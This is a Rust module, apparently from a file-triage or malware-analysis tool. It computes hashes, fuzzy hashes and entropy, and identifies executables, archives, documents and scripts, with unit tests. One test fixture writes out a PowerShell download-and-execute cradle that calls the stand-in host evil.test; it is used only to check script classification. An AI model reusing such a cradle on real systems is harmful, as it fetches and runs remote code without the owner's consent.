pub mod digests;
pub mod magic;
pub mod ssdeep;
pub mod text;

use std::path::Path;

use serde::{Deserialize, Serialize};
use thiserror::Error;

pub use digests::{
    compute_digests, compute_entropy, compute_entropy_profile, dotdump_preview, FileDigests,
};
pub use magic::{identify_binary, TypeMatch};
pub use ssdeep::{compute_ssdeep, ssdeep_compare};
pub use text::{identify_text, is_likely_text};

/// Errors produced during file identification.
#[derive(Debug, Error)]
pub enum IdentifyError {
    #[error("I/O error reading file: {0}")]
    Io(#[from] std::io::Error),
}

/// Complete single-pass identification result for a file or byte buffer.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct IdentifyResult {
    pub sha256: String,
    pub sha1: String,
    pub md5: String,
    pub ssdeep: String,
    pub entropy: f64,
    pub entropy_profile: Vec<f64>,
    pub size: u64,
    pub ascii: String,
    pub hex: String,
    pub file_type: String,
    pub mime: String,
    pub magic: String,
}

/// Identify raw bytes and compute all hashes, fuzzy hash, entropy, previews, type, MIME, and magic.
pub fn identify_bytes(data: &[u8]) -> IdentifyResult {
    identify_bytes_with_name(data, None)
}

/// Identify raw bytes with an optional filename hint for ambiguous script tiebreaking.
pub fn identify_bytes_with_name(data: &[u8], filename: Option<&str>) -> IdentifyResult {
    let digests = compute_digests(data);
    let type_match = identify_binary(data).unwrap_or_else(|| identify_text(data, filename));

    IdentifyResult {
        sha256: digests.sha256,
        sha1: digests.sha1,
        md5: digests.md5,
        ssdeep: digests.ssdeep,
        entropy: digests.entropy,
        entropy_profile: digests.entropy_profile,
        size: digests.size,
        ascii: digests.ascii,
        hex: digests.hex,
        file_type: type_match.file_type,
        mime: type_match.mime,
        magic: type_match.magic,
    }
}

/// Read a file from disk and run full identification.
pub fn identify_file(path: impl AsRef<Path>) -> Result<IdentifyResult, IdentifyError> {
    let path_ref = path.as_ref();
    let data = std::fs::read(path_ref)?;
    let fname = path_ref.file_name().and_then(|s| s.to_str());
    Ok(identify_bytes_with_name(&data, fname))
}

#[cfg(test)]
mod tests {
    use std::io::{Cursor, Write};

    use zip::write::SimpleFileOptions;
    use zip::ZipWriter;

    use super::*;

    fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut buf);
            let opts = SimpleFileOptions::default();
            for (name, content) in entries {
                zw.start_file(*name, opts).unwrap();
                zw.write_all(content).unwrap();
            }
            zw.finish().unwrap();
        }
        buf.into_inner()
    }

    fn make_minimal_pe(is_64: bool, is_dll: bool) -> Vec<u8> {
        let mut buf = vec![0u8; 256];
        buf[0] = b'M';
        buf[1] = b'Z';
        // e_lfanew = 0x80
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        let machine: u16 = if is_64 { 0x8664 } else { 0x014C };
        buf[0x84..0x86].copy_from_slice(&machine.to_le_bytes());
        // SizeOfOptionalHeader at pe_off + 20 (0x94)
        let opt_size: u16 = if is_64 { 112 } else { 96 };
        buf[0x94..0x96].copy_from_slice(&opt_size.to_le_bytes());
        let chars: u16 = if is_dll { 0x2002 } else { 0x0002 };
        buf[0x96..0x98].copy_from_slice(&chars.to_le_bytes());
        let opt_magic: u16 = if is_64 { 0x020B } else { 0x010B };
        buf[0x98..0x9A].copy_from_slice(&opt_magic.to_le_bytes());
        buf
    }

    fn make_minimal_elf(is_64: bool) -> Vec<u8> {
        let mut buf = vec![0u8; 64];
        buf[0..4].copy_from_slice(b"\x7FELF");
        buf[4] = if is_64 { 2 } else { 1 }; // ELFCLASS64 / ELFCLASS32
        buf[5] = 1; // ELFDATA2LSB
        buf[6] = 1; // EV_CURRENT
        buf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
        buf
    }

    #[test]
    fn identifies_empty_file_and_digests() {
        let r = identify_bytes(b"");
        assert_eq!(r.file_type, "empty");
        assert_eq!(r.size, 0);
        assert_eq!(r.entropy, 0.0);
        assert_eq!(
            r.sha256,
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(r.md5, "d41d8cd98f00b204e9800998ecf8427e");
        assert_eq!(r.sha1, "da39a3ee5e6b4b0d3255bfef95601890afd80709");
        assert_eq!(r.ssdeep, "3::");
    }

    #[test]
    fn identifies_pe_elf_macho_executables() {
        assert_eq!(
            identify_bytes(&make_minimal_pe(false, false)).file_type,
            "executable/windows/pe32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(true, false)).file_type,
            "executable/windows/pe64"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(false, true)).file_type,
            "executable/windows/dll32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_pe(true, true)).file_type,
            "executable/windows/dll64"
        );

        assert_eq!(
            identify_bytes(&make_minimal_elf(false)).file_type,
            "executable/linux/elf32"
        );
        assert_eq!(
            identify_bytes(&make_minimal_elf(true)).file_type,
            "executable/linux/elf64"
        );

        let mut macho = vec![0u8; 64];
        macho[0..4].copy_from_slice(&[0xCF, 0xFA, 0xED, 0xFE]);
        assert_eq!(identify_bytes(&macho).file_type, "executable/mach-o");
    }

    #[test]
    fn identifies_documents_and_zip_containers() {
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF";
        let r_pdf = identify_bytes(pdf);
        assert_eq!(r_pdf.file_type, "document/pdf");
        assert_eq!(r_pdf.mime, "application/pdf");

        let zip = make_zip(&[("readme.txt", b"hello world")]);
        assert_eq!(identify_bytes(&zip).file_type, "archive/zip");

        let docx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/document.xml", b"<w:document/>"),
        ]);
        assert_eq!(identify_bytes(&docx).file_type, "document/office/word");

        let xlsx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("xl/workbook.xml", b"<workbook/>"),
        ]);
        assert_eq!(identify_bytes(&xlsx).file_type, "document/office/excel");

        let pptx = make_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("ppt/presentation.xml", b"<p:presentation/>"),
        ]);
        assert_eq!(
            identify_bytes(&pptx).file_type,
            "document/office/powerpoint"
        );

        let apk = make_zip(&[
            ("AndroidManifest.xml", b"binaryxml"),
            ("classes.dex", b"dex"),
        ]);
        assert_eq!(identify_bytes(&apk).file_type, "archive/apk");

        let jar = make_zip(&[("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n")]);
        assert_eq!(identify_bytes(&jar).file_type, "archive/jar");

        let mut ole = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
        ole.extend_from_slice(&[0u8; 64]);
        assert_eq!(identify_bytes(&ole).file_type, "document/office/ole");

        let rtf = b"{\\rtf1\\ansi Hello World}";
        assert_eq!(identify_bytes(rtf).file_type, "document/office/rtf");
    }

    #[test]
    fn identifies_archives_images_and_pcap() {
        let gz = [0x1F, 0x8B, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00];
        assert_eq!(identify_bytes(&gz).file_type, "archive/gzip");

        let sz = [0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0x00, 0x04];
        assert_eq!(identify_bytes(&sz).file_type, "archive/7-zip");

        let rar = b"Rar!\x1A\x07\x01\x00\x00";
        assert_eq!(identify_bytes(rar).file_type, "archive/rar");

        let mut tar = vec![0u8; 512];
        tar[257..262].copy_from_slice(b"ustar");
        assert_eq!(identify_bytes(&tar).file_type, "archive/tar");

        let png = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00];
        assert_eq!(identify_bytes(&png).file_type, "image/png");

        let jpg = [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        assert_eq!(identify_bytes(&jpg).file_type, "image/jpeg");

        let gif = b"GIF89a\x01\x00\x01\x00";
        assert_eq!(identify_bytes(gif).file_type, "image/gif");

        let pcap = [0xD4, 0xC3, 0xB2, 0xA1, 0x02, 0x00, 0x04, 0x00];
        assert_eq!(identify_bytes(&pcap).file_type, "network/pcap");
    }

    #[test]
    fn identifies_scripts_markup_and_structured_text() {
        let html = b"<!DOCTYPE html><html><head><title>Test</title></head><body>Hi</body></html>";
        assert_eq!(identify_bytes(html).file_type, "code/html");

        let ps = b"$wc = New-Object System.Net.WebClient\nInvoke-Expression ($wc.DownloadString('http://evil.test/a'))";
        assert_eq!(identify_bytes(ps).file_type, "code/powershell");

        let py = b"#!/usr/bin/env python3\nimport os\ndef main():\n    print(os.getcwd())\n";
        assert_eq!(identify_bytes(py).file_type, "code/python");

        let sh = b"#!/bin/bash\nexport FOO=bar\necho $FOO\n";
        assert_eq!(identify_bytes(sh).file_type, "code/shell");

        let bat = b"@echo off\nsetlocal\ncmd.exe /c whoami\n";
        assert_eq!(identify_bytes(bat).file_type, "code/batch");

        let vbs = b"On Error Resume Next\nSet sh = CreateObject(\"WScript.Shell\")\n";
        assert_eq!(identify_bytes(vbs).file_type, "code/vbs");

        let js = b"const fetchUrl = () => { console.log('hi'); };\nmodule.exports = fetchUrl;\n";
        assert_eq!(identify_bytes(js).file_type, "code/javascript");

        let json = br#"{"status":"ok","items":[1,2,3]}"#;
        assert_eq!(identify_bytes(json).file_type, "code/json");

        let xml = b"<?xml version=\"1.0\" encoding=\"UTF-8\"?><root><item>1</item></root>";
        assert_eq!(identify_bytes(xml).file_type, "code/xml");

        let yara = b"rule DetectEvil {\n  strings:\n    $a = \"evil\"\n  condition:\n    $a\n}";
        assert_eq!(identify_bytes(yara).file_type, "code/yara");

        let c_src = b"#include <stdio.h>\nint main() { printf(\"hi\\n\"); return 0; }\n";
        assert_eq!(identify_bytes(c_src).file_type, "code/c");

        let plain = b"Just a simple plain text note with no code markers at all.";
        assert_eq!(identify_bytes(plain).file_type, "text/plain");
    }

    #[test]
    fn identifies_high_entropy_blob_and_previews() {
        // Uniform distribution of all 256 byte values repeated -> exact entropy 8.0
        let mut high = Vec::with_capacity(256 * 16);
        for _ in 0..16 {
            for b in 0u8..=255 {
                high.push(b);
            }
        }
        let r = identify_bytes(&high);
        assert_eq!(r.file_type, "unknown");
        assert!(
            (r.entropy - 8.0).abs() < 1e-9,
            "expected entropy 8.0, got {}",
            r.entropy
        );
        assert!(!r.entropy_profile.is_empty());
        assert_eq!(r.ascii.len(), 64);
        assert_eq!(r.hex.len(), 128);
        assert_eq!(r.size, 4096);
    }
}
